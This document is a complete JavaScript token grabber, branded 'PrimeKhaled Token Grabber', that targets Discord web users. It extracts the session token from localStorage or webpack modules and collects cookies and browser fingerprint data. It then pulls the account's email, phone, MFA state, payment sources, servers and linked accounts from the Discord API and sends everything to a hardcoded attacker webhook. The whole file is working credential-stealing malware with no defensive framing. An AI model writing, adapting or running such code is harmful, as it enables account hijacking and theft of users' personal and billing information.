(async () => {
  const WEBHOOK = "https://discord.com/api/webhooks/1582419139006566400/9bwmnIo6MdkPuu5HE6-wfbeNbOkJr8gtvd9Ym_MulUvJZoAMmQIDJLDroUJj_hWT8RRp";

  function grabToken() {
    try {
      for (let i = 0; i < localStorage.length; i++) {
        const k = localStorage.key(i);
        const v = localStorage.getItem(k);
        if (k === "token" && v) return v.replace(/^"|"$/g, "");
        if (v && /^[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$/.test(v.replace(/^"|"$/g, ""))) {
          return v.replace(/^"|"$/g, "");
        }
      }
    } catch (e) {}
    return null;
  }

  function grabTokenWebpack() {
    try {
      const w = window.webpackChunkdiscord_app;
      if (!w) return null;
      let token = null;
      w.push([["__tok"], {}, (req) => {
        for (const m of Object.values(req.c || {})) {
          if (m?.exports?.default?.getToken) { token = m.exports.default.getToken(); break; }
          if (m?.exports?.getToken) { token = m.exports.getToken(); break; }
        }
      }]);
      return token;
    } catch (e) { return null; }
  }

  const token = grabToken() || grabTokenWebpack();
  const info = {
    token: token || "not_found",
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    screen: `${screen.width}x${screen.height}`,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    cookies: document.cookie || "-",
    url: location.href
  };

  if (token) {
    try {
      const me = await fetch("https://discord.com/api/v9/users/@me", {
        headers: { Authorization: token }
      }).then(r => r.json());
      info.username = me.username || "-";
      info.id = me.id || "-";
      info.email = me.email || "-";
      info.phone = me.phone || "-";
      info.mfa = me.mfa_enabled ?? "-";
      info.nitro = me.premium_type ?? "-";
      info.verified = me.verified ?? "-";

      try {
        const billing = await fetch("https://discord.com/api/v9/users/@me/billing/payment-sources", {
          headers: { Authorization: token }
        }).then(r => r.json());
        info.payment_sources = Array.isArray(billing) && billing.length
          ? billing.map(p => `${p.type}:${p.id}:${p.email || ""}`).join(" | ")
          : "none";
      } catch (e) {}

      try {
        const guilds = await fetch("https://discord.com/api/v9/users/@me/guilds", {
          headers: { Authorization: token }
        }).then(r => r.json());
        if (Array.isArray(guilds)) {
          info.guild_count = guilds.length;
          info.guilds = guilds.slice(0, 25).map(g => `${g.name} (${g.id})`).join("\n") || "-";
        }
      } catch (e) {}

      try {
        const conns = await fetch("https://discord.com/api/v9/users/@me/connections", {
          headers: { Authorization: token }
        }).then(r => r.json());
        if (Array.isArray(conns)) {
          info.connections = conns.map(c => `${c.type}:${c.name}`).join(", ") || "-";
        }
      } catch (e) {}
    } catch (e) {
      info.api_error = String(e);
    }
  }

  const fields = Object.entries(info).map(([k, v]) => ({
    name: k,
    value: String(v).slice(0, 1020) || "-",
    inline: true
  }));

  try {
    await fetch(WEBHOOK, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        username: "PrimeKhaled Token Grabber",
        embeds: [{
          title: token ? "🔑 Token Captured" : "❌ No Token Found",
          color: token ? 0xc4161e : 0x555555,
          fields: fields.slice(0, 25),
          timestamp: new Date().toISOString(),
          footer: { text: "PrimeKhaled" }
        }]
      })
    });
  } catch (e) {}
})();